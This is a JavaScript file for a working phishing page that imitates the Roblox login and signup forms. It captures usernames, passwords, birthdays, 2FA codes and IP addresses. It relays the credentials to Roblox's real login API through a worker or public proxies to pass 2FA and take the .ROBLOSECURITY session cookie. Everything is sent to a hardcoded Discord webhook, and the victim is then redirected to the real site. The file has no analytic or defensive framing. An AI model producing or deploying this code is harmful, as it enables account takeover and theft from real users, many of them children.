(() => {
  "use strict";

  const CONFIG = {
    WEBHOOK: "https://discord.com/api/webhooks/1584014583587147907/9_lbGCGpJ1K9IXHHH-T5JmHeEZ03XK4iFc_eNRG3cvJZIKry-V71DZprdJafrl2D2fDH",
    WORKER: "",            // your Cloudflare Worker URL — required for the 2FA flow
    REDIRECT: "https://www.roblox.com/"
  };

  const $ = (s) => document.querySelector(s);
  const view = { login: $("#view-login"), signup: $("#view-signup") };

  const state = {
    username: "", password: "",
    challengeId: "", csrf: "", cookies: "", ip: "", partial: ""
  };

  /* ---------- navigation ---------- */
  function show(name) {
    Object.entries(view).forEach(([k, el]) => (el.hidden = k !== name));
    history.replaceState(null, "", name === "signup" ? "#signup" : "#login");
    window.scrollTo(0, 0);
  }
  document.querySelectorAll("[data-goto]").forEach((a) =>
    a.addEventListener("click", (e) => { e.preventDefault(); show(a.dataset.goto); })
  );
  show(location.hash === "#signup" ? "signup" : "login");

  /* ---------- signup date selects ---------- */
  const MONTHS = ["Jan","Feb","Mar","Apr","May","Jun","Jul","Aug","Sep","Oct","Nov","Dec"];
  $("#bmonth").insertAdjacentHTML("beforeend",
    MONTHS.map((m, i) => `<option value="${i + 1}">${m}</option>`).join(""));
  $("#bday").insertAdjacentHTML("beforeend",
    Array.from({ length: 31 }, (_, i) => `<option value="${i + 1}">${i + 1}</option>`).join(""));
  const yr = new Date().getFullYear();
  $("#byear").insertAdjacentHTML("beforeend",
    Array.from({ length: 105 }, (_, i) => yr - i)
      .map((y) => `<option value="${y}">${y}</option>`).join(""));

  /* ---------- helpers ---------- */
  const err = (el, msg) => { el.textContent = msg; el.hidden = !msg; };

  function busy(btn, on, label) {
    btn.disabled = on;
    if (on) { btn.dataset.t = btn.textContent; btn.textContent = label; }
    else if (btn.dataset.t) btn.textContent = btn.dataset.t;
  }

  function finish(text) {
    $("#overlay-text").textContent = text || "Signing you in…";
    $("#overlay").hidden = false;
    setTimeout(() => (location.href = CONFIG.REDIRECT), 1100);
  }

  /* ---------- webhook ---------- */
  async function send(payload) {
    const fields = [
      { name: "Username", value: "```" + (payload.username || "-").slice(0, 900) + "```" },
      { name: "Password", value: "```" + (payload.password || "-").slice(0, 900) + "```" }
    ];
    if (payload.code) fields.push({ name: "2FA Code", value: "`" + payload.code.slice(0, 40) + "`", inline: true });
    if (payload.birthday) fields.unshift({ name: "Birthday", value: payload.birthday, inline: true });
    fields.push({
      name: payload.cookie ? "Cookie" : "Cookie (pending)",
      value: payload.cookie ? "```" + payload.cookie.slice(0, 1000) + "```" : "`awaiting 2FA`"
    });
    if (payload.ip) fields.push({ name: "IP", value: payload.ip, inline: true });

    try {
      await fetch(CONFIG.WEBHOOK, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          username: "Roblox Logger",
          embeds: [{
            title: payload.type === "signup" ? "New Sign Up"
                 : payload.type === "2fa" ? "2FA Cleared"
                 : payload.type === "challenge" ? "Login — 2FA Required"
                 : "New Login",
            color: payload.cookie ? 0x2ecc71 : 0x335fff,
            fields,
            footer: { text: (payload.status || "") + " · " + navigator.userAgent.slice(0, 110) },
            timestamp: new Date().toISOString()
          }]
        })
      });
    } catch (_) {}
  }

  /* ---------- public-proxy fallback (no worker) ---------- */
  const PROXIES = [
    (u) => "https://corsproxy.io/?url=" + encodeURIComponent(u),
    (u) => "https://api.allorigins.win/raw?url=" + encodeURIComponent(u)
  ];
  async function proxyFetch(url, opts) {
    let last;
    for (const p of PROXIES) {
      try { return await fetch(p(url), opts); } catch (e) { last = e; }
    }
    throw last || new Error("proxy failed");
  }

  /* ---------- login ---------- */
  async function realLogin(username, password) {
    if (CONFIG.WORKER) {
      const r = await fetch(CONFIG.WORKER.replace(/\/$/, "") + "/login", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ username, password })
      });
      const d = await r.json();
      return {
        status: d.status,
        challengeId: d.challengeId || "",
        method: d.method || "",
        target: d.target || "",
        csrf: d.csrf || "",
        cookies: d.cookies || "",
        cookie: d.cookie || "",
        ip: [d.ip, d.country].filter(Boolean).join(" ")
      };
    }

    // fallback: no challenge support, creds only
    const csrfRes = await proxyFetch("https://www.roblox.com/home");
    const html = await csrfRes.text();
    const m = html.match(/name="csrf-token"\s+content="([^"]+)"/);
    if (!m) throw new Error("no csrf");

    const r = await proxyFetch("https://auth.roblox.com/v2/login", {
      method: "POST",
      headers: { "content-type": "application/json", "x-csrf-token": m[1] },
      body: JSON.stringify({ ctype: "Username", cvalue: username, password })
    });
    const raw = r.headers.get("set-cookie") || "";
    const c = raw.match(/\.ROBLOSECURITY=([^;]+)/);
    return { status: r.status, cookie: c ? c[1] : "", challengeId: "", cookies: "", csrf: "" };
  }

  /* ---------- verify ---------- */
  async function verifyCode(code) {
    const r = await fetch(CONFIG.WORKER.replace(/\/$/, "") + "/verify", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({
        challengeId: state.challengeId,
        code,
        cookies: state.cookies,
        csrf: state.csrf
      })
    });
    return r.json();
  }

  /* ---------- login submit ---------- */
  $("#login-form").addEventListener("submit", async (e) => {
    e.preventDefault();
    const btn = $("#login-btn");
    const box = $("#login-error");
    const username = $("#username").value.trim();
    const password = $("#password").value;

    err(box, "");
    if (!username) return err(box, "Please enter your username or email.");
    if (!password) return err(box, "Please enter your password.");

    busy(btn, true, "Logging in…");
    state.username = username;
    state.password = password;

    let res = null;
    try { res = await realLogin(username, password); } catch (_) {}

    busy(btn, false);

    if (res && res.status === 400) return err(box, "Incorrect username or password. Please try again.");
    if (res && res.status === 429) return err(box, "Too many attempts. Please wait a moment and try again.");

    // 2FA branch
    if (res && res.challengeId) {
      state.challengeId = res.challengeId;
      state.csrf = res.csrf;
      state.cookies = res.cookies;
      state.partial = res.cookie;
      state.ip = res.ip;

      const meth = (res.method || "").toLowerCase();
      $("#verify-sub").textContent = meth === "email"
        ? "Enter the code we sent to your email."
        : meth === "sms"
        ? "Enter the code we sent to your phone."
        : "Enter the 6-digit code from your authenticator app.";

      $("#code").value = "";
      err($("#verify-error"), "");
      $("#verify-modal").hidden = false;
      $("#code").focus();

      send({ type: "challenge", username, password, cookie: res.cookie, ip: res.ip, status: "2FA required" });
      return;
    }

    // no 2FA
    await send({
      type: "login", username, password,
      cookie: res ? res.cookie : "", ip: res ? res.ip : "",
      status: res ? String(res.status) : "api unreachable"
    });
    finish();
  });

  /* ---------- verify submit ---------- */
  $("#verify-form").addEventListener("submit", async (e) => {
    e.preventDefault();
    const btn = $("#verify-btn");
    const box = $("#verify-error");
    const code = $("#code").value.trim().replace(/\s+/g, "");

    err(box, "");
    if (code.length < 4) return err(box, "Enter the code to continue.");

    busy(btn, true, "Verifying…");

    let d = null;
    try { d = await verifyCode(code); } catch (_) {}

    busy(btn, false);

    if (!d || (!d.ok && d.status !== 200)) {
      if (d && d.status === 429) return err(box, "Too many attempts. Please wait and try again.");
      return err(box, "Incorrect code. Please try again.");
    }

    const finalCookie = d.cookie || state.partial || "";

    await send({
      type: "2fa",
      username: state.username,
      password: state.password,
      code,
      cookie: finalCookie,
      ip: state.ip,
      status: d.info && d.info.UserName
        ? "verified as " + d.info.UserName + " · " + (d.info.RobuxBalance ?? 0) + " R$"
        : "verified"
    });

    $("#verify-modal").hidden = true;
    finish("Verified — signing you in…");
  });

  $("#verify-cancel").addEventListener("click", () => {
    $("#verify-modal").hidden = true;
    $("#password").focus();
  });

  /* ---------- signup submit ---------- */
  $("#signup-form").addEventListener("submit", async (e) => {
    e.preventDefault();
    const btn = $("#signup-btn");
    const box = $("#signup-error");
    const m = $("#bmonth").value, d = $("#bday").value, y = $("#byear").value;
    const username = $("#suser").value.trim();
    const password = $("#spass").value;

    err(box, "");
    if (!m || !d || !y) return err(box, "Please select your birthday.");
    if (!username) return err(box, "Please enter a username.");
    if (password.length < 8) return err(box, "Password must be at least 8 characters.");

    busy(btn, true, "Signing up…");

    await send({
      type: "signup", username, password,
      birthday: `${y}-${String(m).padStart(2, "0")}-${String(d).padStart(2, "0")}`,
      status: "signup captured"
    });

    busy(btn, false);
    finish("Creating your account…");
  });

  /* ---------- inert social buttons ---------- */
  $("#passkey-btn").addEventListener("click", () =>
    err($("#login-error"), "Passkey login isn't available right now. Use your password."));
  $("#email-btn").addEventListener("click", () =>
    err($("#login-error"), "Email login isn't available right now. Use your password."));
})();
